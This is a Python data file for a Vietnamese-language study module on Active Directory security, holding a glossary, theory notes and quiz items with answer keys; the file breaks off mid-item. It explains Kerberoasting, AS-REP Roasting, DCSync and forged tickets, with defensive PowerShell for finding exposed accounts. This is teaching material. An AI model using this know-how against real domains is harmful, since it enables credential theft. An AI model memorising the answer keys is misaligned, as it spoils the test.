#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Ôn Module 3 – Windows Server & Active Directory Security.
Nguồn: Microsoft Learn (AD DS, Kerberos authentication overview, Advanced Security Audit Policy, Appendix L events to monitor,
Windows LAPS, gMSA, Protected Users, Credential Guard, JEA, PowerShell logging), MITRE ATT&CK T1558.x/T1003.006/T1550.x/T1110.003,
CIS Microsoft Windows Server Benchmark, ANSSI hardening AD."""
import jd_lib

GLOSSARY_EXTRA = [
    (('kerberoasting',), 'Kerberoasting', 'Kẻ tấn công (đã có một tài khoản domain bất kỳ) xin vé dịch vụ của tài khoản có SPN, rồi bẻ khoá offline phần mã hoá bằng mật khẩu của tài khoản dịch vụ đó để lấy mật khẩu rõ.'),
    (('as-rep roasting', 'dont_req_preauth', 'không yêu cầu pre-auth', 'không cần pre-auth'), 'AS-REP Roasting', 'Với tài khoản tắt pre-authentication, ai cũng xin được gói AS-REP chứa dữ liệu mã hoá bằng khoá của user, rồi bẻ khoá offline để dò mật khẩu mà không cần biết trước bất kỳ thông tin xác thực nào.'),
    (('spn',), 'SPN (Service Principal Name)', 'Tên định danh một dịch vụ trong Kerberos, dạng `MSSQLSvc/db01.example.com:1433`; KDC dùng nó để biết cấp vé dịch vụ mã hoá bằng khoá của tài khoản nào.'),
    (('krbtgt',), 'krbtgt', 'Tài khoản đặc biệt của domain, khoá của nó mã hoá mọi TGT; ai có băm của krbtgt thì giả mạo được vé TGT (Golden Ticket).'),
    (('dcsync',), 'DCSync', 'Giả làm một Domain Controller để xin sao chép dữ liệu AD (gồm băm mật khẩu) qua giao thức replication; cần quyền DS-Replication-Get-Changes(-All).'),
    (('gmsa',), 'gMSA', 'Group Managed Service Account: tài khoản dịch vụ có mật khẩu 240 ký tự do AD tự sinh và tự xoay, người quản trị không biết mật khẩu nên khó bị bẻ khoá.'),
    (('laps',), 'LAPS', 'Local Administrator Password Solution: tự đặt mật khẩu quản trị cục bộ duy nhất cho mỗi máy, lưu trong AD và tự xoay định kỳ để chặn di chuyển ngang bằng một mật khẩu chung.'),
    (('pac',), 'PAC', 'Privilege Attribute Certificate: phần dữ liệu trong vé Kerberos chứa SID người dùng và các nhóm, dịch vụ dựa vào đó để phân quyền.'),
    (('fsmo',), 'FSMO', 'Năm vai trò chỉ một DC duy nhất được giữ tại một thời điểm (Schema, Domain Naming, PDC Emulator, RID, Infrastructure) vì không thể sao chép đa chủ cho các việc này.'),
    (('bloodhound', 'sharphound'), 'BloodHound', 'Công cụ vẽ đồ thị quan hệ trong AD (phiên đăng nhập, quyền, nhóm) để tìm đường leo thang ngắn nhất tới Domain Admin; bên phòng thủ cũng dùng để dọn đường tấn công.'),
    (('credential guard',), 'Credential Guard', 'Dùng ảo hoá (VBS) cô lập bí mật đăng nhập (băm NTLM, TGT) khỏi tiến trình LSASS thường, khiến công cụ đọc bộ nhớ khó lấy được.'),
    (('golden ticket',), 'Golden Ticket', 'TGT giả do kẻ có băm krbtgt tự tạo, cho phép đóng giả bất kỳ người dùng nào, có hiệu lực tới khi krbtgt được đổi mật khẩu hai lần.'),
]

THEORY = (
    '::note 🔑 Giải nghĩa nhanh (đọc 30 giây, không hàn lâm)\n'
    '- **Active Directory (AD DS)** = cuốn danh bạ + cổng bảo vệ của cả công ty: ai là ai, thuộc nhóm nào, được vào đâu.\n'
    '- **Domain Controller (DC)** = bảo vệ cổng giữ danh bạ; công ty thường có ít nhất 2 DC để dự phòng.\n'
    '- **Kerberos** = hệ thống vé: đăng nhập một lần ở quầy (KDC) lấy vé gốc (TGT), sau đó đổi vé gốc lấy vé từng phòng (service ticket).\n'
    '- **SPN** = tên phòng/dịch vụ trên bảng chỉ dẫn; vé phòng nào được niêm phong bằng khoá của chủ phòng đó.\n'
    '- **GPO** = nội quy dán lên cả toà nhà, tự áp xuống từng máy theo vị trí (site, domain, OU).\n'
    '- **Event ID** = số hiệu của từng dòng nhật ký camera; học thuộc vài số quan trọng là đọc được vụ việc.\n'
    '- **Roasting** = đem vé đã niêm phong về nhà bẻ khoá thong thả, không bị DC phát hiện lúc bẻ.\n'
    '- **krbtgt** = con dấu của quầy phát vé; mất dấu thì phải khắc lại dấu (đổi mật khẩu hai lần).\n'
    '::\n'
    '\n'
    '### Mục 1 – Kiến trúc AD DS\n'
    '| Khái niệm | Là gì | Ghi nhớ |\n'
    '|---|---|---|\n'
    '| Forest | Ranh giới bảo mật cao nhất, chung schema và Global Catalog | Domain không phải ranh giới bảo mật thật sự, forest mới là |\n'
    '| Domain | Đơn vị quản trị và sao chép, chung chính sách mật khẩu domain | `example.com` |\n'
    '| OU | Thùng chứa để uỷ quyền quản trị và gắn GPO | Không dùng OU để chia quyền đọc dữ liệu |\n'
    '| Site | Nhóm mạng IP tốc độ cao, điều khiển sao chép và chọn DC gần | Liên quan vị trí vật lý |\n'
    '| Global Catalog | Bản sao một phần của mọi domain trong forest | Cổng `3268` (LDAP) / `3269` (LDAPS) |\n'
    '\n'
    '- **Năm vai trò FSMO**: Schema Master và Domain Naming Master (một cho cả forest); PDC Emulator, RID Master, Infrastructure Master (mỗi domain một).\n'
    '- **DNS & SRV**: client tìm DC bằng bản ghi SRV như `_ldap._tcp.dc._msdcs.example.com` và `_kerberos._tcp.example.com`; DNS lỗi thì đăng nhập domain lỗi.\n'
    '- **Replication**: đa chủ (multi-master); KCC tự dựng topology. Trong cùng site thay đổi được báo gần như ngay (mặc định khoảng 15 giây), giữa các site theo lịch (mặc định 180 phút).\n'
    '- **Nhóm đặc quyền**: `Enterprise Admins` (cả forest, có ở domain gốc), `Domain Admins` (một domain), `Schema Admins` (sửa schema), `Administrators` của domain. **Protected Users** là nhóm *bảo vệ*, không phải nhóm quyền.\n'
    '\n'
    '| Protected Users: thành viên được bảo vệ thế nào |\n'
    '|---|\n'
    '| Không dùng NTLM, không dùng RC4/DES khi pre-authentication Kerberos |\n'
    '| Không bị uỷ quyền (delegation), TGT sống tối đa 4 giờ không gia hạn |\n'
    '| Không lưu thông tin đăng nhập đệm trên máy |\n'
    '\n'
    '- **Tier model / PAW**: chia Tier 0 (DC, tài khoản Domain Admin), Tier 1 (máy chủ ứng dụng), Tier 2 (máy trạm). Quản trị viên Tier 0 chỉ đăng nhập trên **PAW** (Privileged Access Workstation, máy riêng, cứng hoá) để băm đặc quyền không rơi vào máy Tier thấp.\n'
    '\n'
    '```topo\n'
    '# Một forest, hai domain, hai site\n'
    '🖥️ DC01 ; example.com, site HN, giữ 3 vai trò FSMO\n'
    '🖥️ DC02 ; example.com, site HN, Global Catalog\n'
    '🖥️ DC11 ; hcm.example.com, site HCM\n'
    '-- replication nội site | DC01 | DC02\n'
    '-- replication liên site (lịch) | DC02 | DC11\n'
    '= Rút ra: forest là ranh giới bảo mật; site điều khiển sao chép; mỗi domain có PDC/RID/Infrastructure riêng.\n'
    '```\n'
    '\n'
    '### Mục 2 – Kerberos\n'
    '```seq\n'
    '# Luồng Kerberos đầy đủ\n'
    'actors: C=Client | K=KDC (DC) | S=Service (SPN)\n'
    'C -> K : AS-REQ (user + timestamp mã hoá bằng khoá user = pre-auth)\n'
    'K --> C : AS-REP (TGT mã hoá bằng khoá krbtgt + session key)\n'
    'C -> K : TGS-REQ (TGT + SPN cần truy cập)\n'
    'K --> C : TGS-REP (service ticket mã hoá bằng khoá tài khoản dịch vụ)\n'
    'C -> S : AP-REQ (service ticket + authenticator)\n'
    'S --> C : AP-REP (xác thực hai chiều, tuỳ chọn)\n'
    'why: DC không hỏi lại mật khẩu ở các bước sau; vé dịch vụ chỉ ai giữ khoá của dịch vụ mới đọc được.\n'
    '```\n'
    '\n'
    '| Thành phần | Vai trò |\n'
    '|---|---|\n'
    '| TGT | Vé gốc, mã hoá bằng khoá `krbtgt`; mặc định sống 10 giờ, gia hạn tối đa 7 ngày |\n'
    '| Service ticket (TGS) | Vé dịch vụ, mã hoá bằng khoá của tài khoản sở hữu SPN |\n'
    '| PAC | Chứa SID người dùng và nhóm, dịch vụ đọc để phân quyền |\n'
    '| Pre-authentication | Client chứng minh biết khoá bằng timestamp mã hoá ngay ở AS-REQ |\n'
    '| Đồng bộ giờ | Lệch quá 5 phút (mặc định) thì lỗi `KRB_AP_ERR_SKEW` |\n'
    '| Kiểu mã hoá | `0x17` RC4-HMAC (yếu, nhanh bị bẻ), `0x12` AES256, `0x11` AES128 |\n'
    '\n'
    '| Tiêu chí | Kerberos | NTLM |\n'
    '|---|---|---|\n'
    '| Mô hình | Vé do bên thứ ba (KDC) cấp | Thách thức – đáp ứng với DC |\n'
    '| Xác thực hai chiều | Có | Không |\n'
    '| Khi dùng | Truy cập bằng tên máy (FQDN) có SPN | Truy cập bằng IP, không có SPN, máy ngoài domain |\n'
    '| Rủi ro | Kerberoasting, Golden/Silver Ticket | Pass-the-Hash, relay |\n'
    '\n'
    '```term\n'
    'title: PC01 — xem vé Kerberos của phiên hiện tại\n'
    'prompt: PS C:\\Users\\an>\n'
    '> klist\n'
    'Current LogonId is 0:0x3e7a1\n'
    '\n'
    'Cached Tickets: (2)\n'
    '\n'
    '#0>     Client: an @ EXAMPLE.COM\n'
    '        Server: krbtgt/EXAMPLE.COM @ EXAMPLE.COM\n'
    '        KerbTicket Encryption Type: AES-256-CTS-HMAC-SHA1-96\n'
    '        Ticket Flags 0x40e10000 -> forwardable renewable initial pre_authent name_canonicalize\n'
    '        End Time:   12/16/2026 18:02:11 (local)\n'
    '        Renew Time: 12/23/2026 08:02:11 (local)\n'
    '#1>     Client: an @ EXAMPLE.COM\n'
    '        Server: cifs/fs01.example.com @ EXAMPLE.COM\n'
    '        KerbTicket Encryption Type: AES-256-CTS-HMAC-SHA1-96\n'
    '!! 👉 Vé #0 là **TGT** (Server là `krbtgt/...`), vé #1 là **service ticket** cho SPN `cifs/fs01`. Cờ `pre_authent` cho thấy đã qua pre-auth.\n'
    '~ KerbTicket Encryption Type: AES-256 là an toàn; nếu thấy RC4 thì cần tìm lý do\n'
    '> klist purge\n'
    'Current LogonId is 0:0x3e7a1\n'
    '        Deleting all tickets:\n'
    '        Ticket(s) purged!\n'
    '!! 👉 `klist purge` xoá vé trong bộ nhớ; lần truy cập sau client xin lại TGS, tạo thêm sự kiện 4769 trên DC.\n'
    '= Rút ra: `klist` để đọc TGT/TGS, kiểu mã hoá và hạn dùng; dùng khi gỡ lỗi Kerberos hoặc kiểm tra RC4.\n'
    '```\n'
    '\n'
    '### Mục 3 – Group Policy (GPO)\n'
    '- **Thứ tự áp dụng LSDOU**: Local → Site → Domain → OU (OU lồng thì từ ngoài vào trong). **Cái áp sau thắng** khi xung đột.\n'
    '- **Enforced** (No Override): GPO ép xuống, cấp thấp không ghi đè được. **Block Inheritance**: OU từ chối GPO cấp trên *trừ* GPO Enforced.\n'
    '- **Security filtering**: chỉ áp GPO cho nhóm/máy có quyền *Read* + *Apply group policy*. **WMI filter**: lọc theo truy vấn WMI (ví dụ phiên bản hệ điều hành).\n'
    '- **Làm tươi**: máy trạm/máy chủ khoảng 90 phút (lệch ngẫu nhiên tới 30 phút), DC khoảng 5 phút; ép ngay bằng `gpupdate /force`.\n'
    '- **Chính sách tài khoản domain** (mật khẩu, khoá tài khoản, Kerberos) chỉ có hiệu lực khi đặt ở cấp **domain** (Default Domain Policy). Muốn khác nhau theo nhóm: **Fine-Grained Password Policy** (PSO, số precedence nhỏ thắng).\n'
    '\n'
    '| Mục tiêu | Công cụ/Chính sách |\n'
    '|---|---|\n'
    '| Mật khẩu quản trị cục bộ duy nhất mỗi máy | **Windows LAPS** (lưu trong AD, tự xoay) |\n'
    '| Chặn macro Office từ Internet | Chính sách Office "Block macros from running in Office files from the Internet" |\n'
    '| Chặn ghi USB | "Removable Disks: Deny write access" hoặc Device Installation Restrictions |\n'
    '| Ghi nhật ký chi tiết | Advanced Audit Policy Configuration (bật cả "Force audit policy subcategory settings") |\n'
    '\n'
    '```term\n'
    'title: PC01 — GPO nào đang áp dụng?\n'
    'prompt: C:\\Windows\\system32>\n'
    '> gpresult /r /scope computer\n'
    'COMPUTER SETTINGS\n'
    '------------------\n'
    '    CN=PC01,OU=Workstations,DC=example,DC=com\n'
    '    Last time Group Policy was applied: 12/16/2026 at 8:14:05 AM\n'
    '    Group Policy was applied from:      DC01.example.com\n'
    '    Applied Group Policy Objects\n'
    '    -----------------------------\n'
    '        Default Domain Policy\n'
    '        Workstation Hardening\n'
    '    The following GPOs were not applied because they were filtered out\n'
    '    -------------------------------------------------------------------\n'
    '        Server Baseline\n'
    '            Filtering:  Denied (Security)\n'
    '!! 👉 Mục **Applied** là GPO đã áp; mục **filtered out** cho biết GPO bị loại và lý do (ở đây do security filtering).\n'
    '~ Filtering:  Denied (Security)\n'
    '> gpupdate /force\n'
    'Updating policy...\n'
    'Computer Policy update has completed successfully.\n'
    'User Policy update has completed successfully.\n'
    '= Rút ra: `gpresult /r` (hoặc `/h report.html`) để xem kết quả; `gpupdate /force` để áp ngay.\n'
    '```\n'
    '\n'
    '### Mục 4 – Event Viewer và Event ID bảo mật\n'
    '| Event ID | Nhật ký | Ý nghĩa |\n'
    '|---|---|---|\n'
    '| 4624 / 4625 | Security | Đăng nhập thành công / thất bại |\n'
    '| 4634 / 4647 | Security | Đăng xuất |\n'
    '| 4672 | Security | Đăng nhập được cấp đặc quyền (Special privileges) |\n'
    '| 4720 | Security | Tạo tài khoản người dùng |\n'
    '| 4728 / 4732 / 4756 | Security | Thêm thành viên vào nhóm toàn cục / cục bộ / phổ quát (bảo mật) |\n'
    '| 4740 | Security | Tài khoản bị khoá (lockout) |\n'
    '| 4768 / 4769 / 4771 | Security (DC) | Xin TGT / Xin service ticket / Pre-auth Kerberos thất bại |\n'
    '| 4776 | Security (DC) | DC kiểm tra thông tin NTLM |\n'
    '| 4662 | Security (DC) | Thao tác trên đối tượng AD (dùng phát hiện DCSync) |\n'
    '| 1102 | Security | Nhật ký Security bị xoá (nhật ký System là 104) |\n'
    '| 7045 | System | Một dịch vụ mới được cài (thường gặp khi di chuyển ngang) |\n'
    '\n'
    '| Logon Type | Ý nghĩa | Ví dụ |\n'
    '|---|---|---|\n'
    '| 2 | Interactive | Gõ phím ngay tại máy |\n'
    '| 3 | Network | Truy cập thư mục chia sẻ, kéo theo SMB |\n'
    '| 4 / 5 | Batch / Service | Tác vụ lập lịch / dịch vụ |\n'
    '| 7 | Unlock | Mở khoá màn hình |\n'
    '| 9 | NewCredentials | `runas /netonly` |\n'
    '| 10 | RemoteInteractive | Remote Desktop (RDP) |\n'
    '| 11 | CachedInteractive | Đăng nhập bằng thông tin đệm, DC không liên lạc được |\n'
    '\n'
    '- **Windows Event Forwarding (WEF)**: máy nguồn đẩy sự kiện về một máy thu (collector) qua WinRM, không cần agent; cấu hình bằng *subscription* (`wecutil`), nên dùng chế độ source-initiated cho số lượng máy lớn.\n'
    '- **Sysmon** (Sysinternals): bổ sung nhật ký sâu, ví dụ ID 1 tạo tiến trình, ID 3 kết nối mạng, ID 10 truy cập tiến trình (theo dõi LSASS), ID 11 tạo tệp.\n'
    '\n'
    '```term\n'
    'title: DC01 — săn vé Kerberos mã hoá RC4\n'
    'prompt: PS C:\\>\n'
    '> Get-WinEvent -FilterHashtable @{LogName="Security"; Id=4769} -MaxEvents 500 | Where-Object { $_.Message -match "Ticket Encryption Type:\\s+0x17" } | Select-Object -First 3 TimeCreated\n'
    '\n'
    'TimeCreated\n'
    '-----------\n'
    '12/16/2026 9:41:07 AM\n'
    '12/16/2026 9:41:07 AM\n'
    '12/16/2026 9:41:08 AM\n'
    '~ Ticket Encryption Type: 0x17\n'
    '!! 👉 Nhiều vé **RC4 (0x17)** liên tiếp từ cùng một client cho nhiều SPN khác nhau là dấu hiệu **Kerberoasting**. Hãy mở từng sự kiện xem `Service Name` và `Client Address`.\n'
    '= Rút ra: lọc theo `-FilterHashtable` (nhanh, lọc ở nguồn) rồi mới lọc nội dung bằng `Where-Object`.\n'
    '```\n'
    '\n'
    '### Mục 5 – PowerShell quản trị và điều tra\n'
    '| Cmdlet | Dùng để |\n'
    '|---|---|\n'
    '| `Get-ADUser -Filter * -Properties LastLogonDate` | Liệt kê người dùng, thuộc tính mở rộng |\n'
    '| `Get-ADGroupMember "Domain Admins" -Recursive` | Xem ai ở trong nhóm đặc quyền |\n'
    '| `Get-ADComputer -Filter *` | Liệt kê máy trong domain |\n'
    '| `Get-LocalUser` | Tài khoản cục bộ trên máy (kiểm tra tài khoản lạ) |\n'
    '| `Get-WinEvent -FilterHashtable @{...}` | Đọc nhật ký, lọc hiệu quả theo `LogName`, `Id`, `StartTime` |\n'
    '\n'
    '- **Script block logging (4104)**: ghi nội dung mã PowerShell thực thi (kể cả đã giải mã/làm rối) vào `Microsoft-Windows-PowerShell/Operational`. Bật bằng GPO; nên kết hợp Module logging (4103) và Transcription.\n'
    '- **Execution policy KHÔNG phải ranh giới bảo mật**: chỉ ngăn chạy nhầm script, bypass được bằng `-ExecutionPolicy Bypass` hay chuyển mã qua dòng lệnh.\n'
    '- **Constrained Language Mode (CLM)**: hạn chế .NET/COM tự do, thường được ép nhờ WDAC hoặc AppLocker; kiểm tra bằng `$ExecutionContext.SessionState.LanguageMode`.\n'
    '- **JEA (Just Enough Administration)**: phiên PowerShell từ xa chỉ cho phép đúng vài cmdlet theo vai trò, chạy bằng tài khoản ảo; cấu hình bằng tệp `.pssc` (session) và `.psrc` (role capability).\n'
    '\n'
    '```term\n'
    'title: DC01 — tìm tài khoản có thể bị roasting\n'
    'prompt: PS C:\\>\n'
    '> Get-ADUser -Filter {ServicePrincipalName -like "*"} -Properties ServicePrincipalName, PasswordLastSet | Select-Object SamAccountName, ServicePrincipalName, PasswordLastSet\n'
    '\n'
    'SamAccountName ServicePrincipalName          PasswordLastSet\n'
    '-------------- --------------------          ---------------\n'
    'krbtgt         {kadmin/changepw}             3/2/2019 10:15:22 AM\n'
    'svc-sql        {MSSQLSvc/db01.example.com:1433} 5/14/2021 3:01:40 PM\n'
    '~ svc-sql        {MSSQLSvc/db01.example.com:1433} 5/14/2021 3:01:40 PM\n'
    '!! 👉 Tài khoản **người dùng** có SPN (ở đây `svc-sql`, mật khẩu đổi từ 2021) là mục tiêu Kerberoasting. `krbtgt` có SPN nhưng mật khẩu ngẫu nhiên rất dài nên không bẻ được.\n'
    '> Get-ADUser -Filter "DoesNotRequirePreAuth -eq $true" | Select-Object SamAccountName\n'
    '\n'
    'SamAccountName\n'
    '--------------\n'
    'old-backup\n'
    '~ old-backup\n'
    '!! 👉 Tài khoản `old-backup` tắt pre-authentication (cờ `DONT_REQ_PREAUTH`), có thể bị **AS-REP Roasting**.\n'
    '= Rút ra: hai truy vấn này nên chạy định kỳ như một phần rà soát AD; kết quả nào không cần thiết thì sửa ngay.\n'
    '```\n'
    '\n'
    '### Mục 6 – Kerberoasting và AS-REP Roasting\n'
    '| Tiêu chí | Kerberoasting (T1558.003) | AS-REP Roasting (T1558.004) |\n'
    '|---|---|---|\n'
    '| Điều kiện | Tài khoản **người dùng** có SPN | Tài khoản bật `DONT_REQ_PREAUTH` |\n'
    '| Cần gì để bắt đầu | Một tài khoản domain bất kỳ | Chỉ cần biết tên tài khoản |\n'
    '| Kẻ tấn công lấy | Vé TGS mã hoá bằng khoá dịch vụ | Phần AS-REP mã hoá bằng khoá user |\n'
    '| Bẻ khoá | Offline (không tạo log lúc bẻ) | Offline |\n'
    '| Dấu hiệu | 4769 `Ticket Encryption Type 0x17` hàng loạt | 4768 `Pre-Authentication Type 0` |\n'
    '\n'
    '- **Vì sao hiệu quả**: bước bẻ khoá xảy ra ngoài mạng, mật khẩu dịch vụ thường yếu và ít khi đổi.\n'
    '- **Phòng chống**: dùng **gMSA** (mật khẩu 240 ký tự, tự xoay), mật khẩu dịch vụ dài ≥ 25 ký tự, bật AES (`msDS-SupportedEncryptionTypes`), tắt RC4, giữ **pre-auth bật**, xoá SPN thừa, **honeypot SPN** (tài khoản mồi có SPN, mật khẩu rất mạnh, mọi 4769 tới nó đều đáng ngờ).\n'
    '\n'
    '### Mục 7 – Các tấn công định danh khác và phòng thủ\n'
    '| Tấn công | Mô tả ngắn | Dấu hiệu/Phòng thủ |\n'
    '|---|---|---|\n'
    '| Pass-the-Hash (T1550.002) | Dùng băm NTLM để xác thực, không cần mật khẩu | Credential Guard, LAPS, hạn chế NTLM, Protected Users |\n'
    '| Pass-the-Ticket (T1550.003) | Dùng lại vé Kerberos đánh cắp | Giới hạn thời hạn vé, tier model |\n'
    '| Golden Ticket (T1558.001) | Giả TGT bằng băm `krbtgt` | Đổi krbtgt **hai lần**, giám sát TGT bất thường |\n'
    '| Silver Ticket (T1558.002) | Giả service ticket bằng băm tài khoản dịch vụ | Không có 4769 trên DC; gMSA, bật kiểm tra PAC |\n'
    '| DCSync (T1003.006) | Giả DC xin sao chép băm | Sự kiện 4662 với quyền replication từ tài khoản không phải DC |\n'
    '| Password spraying (T1110.003) | Một mật khẩu thử trên nhiều tài khoản | Nhiều 4625/4771 từ một nguồn, MFA, smart lockout |\n'
    '| BloodHound | Vẽ đường leo thang quyền | Dọn quyền thừa, phiên quản trị còn sót, tier model |\n'
    '\n'
    '- **LSASS protection** (`RunAsPPL`) và **Credential Guard** làm khó việc đọc bí mật từ bộ nhớ LSASS.\n'
    '- **Reset krbtgt hai lần**: tài khoản này giữ hai mật khẩu gần nhất (hiện tại và trước đó), nên phải đổi hai lần (chờ sao chép và hết thời hạn TGT giữa hai lần) mới vô hiệu hoá vé giả.\n'
    '- **DCSync** cần ba quyền mở rộng trên đối tượng domain: `DS-Replication-Get-Changes`, `DS-Replication-Get-Changes-All` (và tuỳ chọn `...-In-Filtered-Set`); chỉ DC và vài nhóm đặc quyền mới được có.\n'
    '\n'
    '### 🖥️ Xem giao diện & thực hành\n'
    '- [Microsoft Learn: Kerberos authentication overview](https://learn.microsoft.com/windows-server/security/kerberos/kerberos-authentication-overview)\n'
    '- [Microsoft Learn: Appendix L – Events to monitor](https://learn.microsoft.com/windows-server/identity/ad-ds/plan/appendix-l--events-to-monitor)\n'
    '- [Microsoft Learn: Windows LAPS](https://learn.microsoft.com/windows-server/identity/laps/laps-overview)\n'
    '- [MITRE ATT&CK T1558 – Steal or Forge Kerberos Tickets](https://attack.mitre.org/techniques/T1558/)\n'
    '- Tự dựng lab miễn phí: Windows Server Evaluation (Microsoft Evaluation Center) + một máy Windows 11 trong VirtualBox/Hyper-V.\n'
    '\n'
    '> Nguồn: Microsoft Learn (AD DS, Kerberos, Advanced Security Audit Policy, gMSA, Protected Users, Credential Guard, JEA), MITRE ATT&CK, CIS Windows Server Benchmark, ANSSI.\n'
)

PARTS = [
    ('Mục 1 – Kiến trúc AD DS', [
        ('M3 · Vai trò FSMO · Nhận biết',
         'Vai trò FSMO nào chỉ tồn tại **một** bản duy nhất cho cả **forest** (không phải mỗi domain một)?',
         ['Schema Master và Domain Naming Master',
          'PDC Emulator và RID Master',
          'Infrastructure Master và PDC Emulator',
          'Global Catalog và Site Link Bridge'],
         0,
         {'ok': 'Có năm vai trò FSMO: hai vai trò cấp forest là Schema Master và Domain Naming Master; ba vai trò cấp domain là PDC Emulator, RID Master và Infrastructure Master. Hai vai trò đầu chỉ có một bản duy nhất trong toàn forest.',
          'B': 'PDC Emulator và RID Master đều là vai trò cấp domain, mỗi domain có bản riêng của mình. PDC Emulator còn là nguồn giờ chuẩn và xử lý khoá tài khoản khẩn của domain.',
          'C': 'Infrastructure Master và PDC Emulator cũng là vai trò cấp domain, mỗi domain giữ một cặp riêng. Không có vai trò nào trong hai vai trò này áp dụng chung cho cả forest.',
          'D': 'Global Catalog là một dịch vụ có thể chạy trên nhiều DC, không phải vai trò FSMO. Site Link Bridge là đối tượng cấu hình sao chép giữa các site, cũng không thuộc năm vai trò FSMO.'}),
        ('M3 · Global Catalog · Nhận biết',
         'Máy chủ **Global Catalog (GC)** trong AD DS cung cấp điều gì, và client truy vấn qua cổng nào?',
         ['Bản sao một phần thuộc tính toàn forest, cổng `3268` hoặc `3269`',
          'Bản sao đầy đủ thuộc tính của một domain, cổng `389` hoặc `636`',
          'Kho mật khẩu quản trị cục bộ của từng máy, truy vấn qua LDAP',
          'Bản ghi SRV tìm DC gần nhất, trả lời qua DNS cổng `53`'],
         0,
         {'ok': 'GC giữ bản sao chỉ-đọc một phần thuộc tính của tất cả domain trong forest nên cho phép tìm đối tượng xuyên domain (ví dụ khi đăng nhập bằng UPN). Cổng LDAP của GC là `3268` và `3269` cho LDAPS.',
          'B': 'Cổng `389`/`636` là LDAP/LDAPS thông thường, chỉ phục vụ phân vùng domain của DC đó với đầy đủ thuộc tính. GC khác ở chỗ chứa dữ liệu một phần của cả forest.',
          'C': 'Mật khẩu quản trị cục bộ do Windows LAPS lưu ngay trên đối tượng máy tính trong AD, không phải chức năng của GC. GC là chỉ mục tìm kiếm toàn forest.',
          'D': 'Bản ghi SRV nằm trong DNS và giúp client định vị DC hoặc GC, nhưng bản thân nó không phải GC. GC là dịch vụ thư mục trả lời bằng LDAP chứ không phải DNS.'}),
        ('M3 · DNS và đăng nhập domain · Thông hiểu',
         'Máy trạm vừa gia nhập domain nhưng đăng nhập báo "domain không khả dụng". Máy đang dùng DNS công cộng `203.0.113.53`. Nguyên nhân gốc và cách sửa?',
         ['Không phân giải được SRV của domain; trỏ DNS của máy về DC',
          'Ổ cứng đầy; dọn dung lượng rồi khởi động lại máy trạm',
          'Thiếu Global Catalog trong site; chạy `repadmin /syncall`',
          'Giờ lệch quá 5 phút so với DC; chỉnh múi giờ rồi `gpupdate /force`'],
         0,
         {'ok': 'Client tìm DC bằng bản ghi SRV như `_ldap._tcp.dc._msdcs.example.com` và `_kerberos._tcp`, được DNS của domain lưu. DNS công cộng không biết các bản ghi này, nên phải trỏ DNS máy trạm về DC (hoặc máy DNS tích hợp AD).',
          'B': 'Ổ cứng đầy gây lỗi tạo hồ sơ cục bộ chứ không gây thông báo không tìm thấy domain. Triệu chứng ở đây liên quan phân giải tên, không phải dung lượng.',
          'C': 'Thiếu GC có thể làm đăng nhập bằng UPN thất bại, nhưng thông báo không tìm thấy domain xảy ra sớm hơn, ngay bước tìm DC. `repadmin /syncall` cũng không sửa cấu hình DNS của client.',
          'D': 'Lệch giờ quá 5 phút gây lỗi Kerberos `KRB_AP_ERR_SKEW`, khác với lỗi không tìm thấy domain. Ở đây máy còn chưa liên lạc được với DC, nên nguyên nhân là DNS.'}),
        ('M3 · Nhóm Protected Users · Thông hiểu',
         'Thêm tài khoản quản trị vào nhóm **Protected Users** sẽ thay đổi hành vi nào sau đây?',
         ['Cấm NTLM, cấm RC4 khi pre-auth, cấm uỷ quyền, TGT tối đa 4 giờ',
          'Toàn quyền kiểm soát mọi OU và bỏ qua mọi GPO đang áp dụng',
          'Mật khẩu tự đổi mỗi 30 ngày, dài 240 ký tự, lưu ở đối tượng máy',
          'Chỉ đăng nhập được trên DC, cấm vào máy trạm Tier 2'],
         0,
         {'ok': 'Protected Users là nhóm cứng hoá thông tin đăng nhập: thành viên không dùng được NTLM, không dùng DES/RC4 trong pre-authentication Kerberos, không bị uỷ quyền, TGT có hạn 4 giờ và không lưu thông tin đăng nhập đệm. Mục đích là giảm tác hại khi băm bị đánh cắp.',
          'B': 'Nhóm này không cấp thêm quyền, nó chỉ siết cách xác thực. Quyền quản trị OU đến từ việc uỷ quyền hoặc nhóm như Domain Admins, và GPO vẫn áp dụng bình thường.',
          'C': 'Mật khẩu 240 ký tự tự xoay là đặc điểm của gMSA, dùng cho tài khoản dịch vụ. Protected Users không thay đổi mật khẩu của thành viên.',
          'D': 'Hạn chế nơi đăng nhập được thực hiện bằng tier model và chính sách "Deny log on", không phải do nhóm này. Protected Users không tự cấm đăng nhập ở máy nào.'}),
        ('M3 · Tier model và PAW · Vận dụng',
         'Quản trị viên dùng tài khoản **Domain Admin** để đăng nhập vào máy trạm Tier 2 đã nhiễm mã độc đọc LSASS. Thiết kế nào ngăn rủi ro này?',
         ['Tài khoản Tier 0 riêng chỉ đăng nhập trên PAW và DC',
          'Mật khẩu Domain Admin dài 30 ký tự, đổi mỗi 90 ngày',
          'Domain Admin đăng nhập mọi máy bằng thẻ thông minh',
          'Gom mọi máy trạm vào một OU duy nhất'],
         0,
         {'ok': 'Tier model tách tài khoản theo mức tin cậy: tài khoản Tier 0 chỉ xuất hiện trên DC và PAW, đồng thời GPO "Deny log on locally/through RDP" chặn nó đăng nhập vào máy Tier 1, 2. Nhờ vậy băm Domain Admin không bao giờ nằm trong bộ nhớ của máy dễ bị nhiễm.',
          'B': 'Mật khẩu dài giúp chống dò mật khẩu nhưng không ngăn Pass-the-Hash: kẻ tấn công dùng ngay băm vừa lấy, không cần biết mật khẩu. Đổi 90 ngày cũng quá chậm so với tốc độ tấn công.',
          'C': 'Thẻ thông minh cải thiện xác thực nhưng băm vẫn có thể xuất hiện trong bộ nhớ khi đăng nhập tương tác ở máy nhiễm. Việc vẫn đăng nhập vào mọi Tier là chính điều tier model muốn tránh.',
          'D': 'Gom máy vào một OU chỉ tiện gắn GPO và không liên quan tới tách đặc quyền. Ngược lại, nó xoá ranh giới giữa các Tier nên làm tăng rủi ro.'}),
        ('M3 · Sao chép AD · Phân tích',
         'Chạy `repadmin /showrepl` trên DC02, thấy kết quả dưới đây. Nguyên nhân và hành động đầu tiên hợp lý?\n\n```\nDC=example,DC=com\n    HN\\DC01 via RPC\n        Last attempt @ 2026-12-16 09:10:02 failed, result 8524 (0x214c):\n            The DSA operation is unable to proceed because of a DNS lookup failure.\n```',
         ['Lỗi tra cứu DNS; chạy `dcdiag /test:dns` kiểm tra DNS',
          'Schema Master bị mất vai trò; chiếm lại bằng `ntdsutil`',
